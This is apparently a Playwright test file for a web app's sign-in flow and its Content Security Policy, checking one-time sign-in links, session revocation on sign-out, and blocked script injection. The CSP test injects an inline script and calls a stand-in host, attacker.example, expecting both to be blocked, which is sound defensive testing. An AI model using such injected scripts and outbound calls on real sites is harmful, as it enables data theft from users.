import { API, expect, test } from "./lab";
import { signedOut, signInLink } from "./session";

const shot = (name: string) => ({ path: `test-results/shots/${name}.png` });

test.describe("signing in", () => {
  test.use({ storageState: signedOut });

  test("a link signs in once, leaves nothing in the address, and signing out ends it", async ({ page, errors }) => {
    await page.goto("/");
    await expect(page.getByText("There is no password")).toBeVisible();
    await page.screenshot(shot("sign-in"));

    await page.goto(signInLink());
    await page.reload();
    await expect(page.getByRole("heading", { name: "Operations", exact: true })).toBeVisible();
    expect(page.url()).toBe("http://localhost:4173/");
    expect(await page.context().cookies()).toEqual([]);
    const session = await page.evaluate(() => localStorage.getItem("rhyftwalker.session"));

    await page.getByRole("button", { name: "Sign out" }).click();
    await expect(page.getByText("There is no password")).toBeVisible();
    const after = await page.request.get(`${API}/operations`, { headers: { Authorization: `Bearer ${session}` } });
    expect(after.status()).toBe(401);

    await page.getByLabel("Or paste the link here").fill(signInLink());
    await page.getByRole("button", { name: "Sign in" }).click();
    await expect(page.getByRole("alert")).toBeVisible();
    await page.screenshot(shot("sign-in-refused"));
    expect(errors.splice(0)).toEqual([expect.stringContaining("401")]);
  });
});

test("the interface runs only its own code", async ({ page, lab, errors }) => {
  await page.goto(`/operations/${lab.op}/hosts`);
  await expect(page.getByRole("button", { name: /db-01/ })).toBeVisible();
  const ran = await page.evaluate(async () => {
    const script = document.createElement("script");
    script.textContent = "window.injected = true";
    document.body.append(script);
    const away = await fetch("http://attacker.example/").then(() => "sent", () => "blocked");
    return { injected: "injected" in window, away };
  });
  expect(ran).toEqual({ injected: false, away: "blocked" });
  expect(errors.splice(0).join(" ")).toContain("Content Security Policy");
});
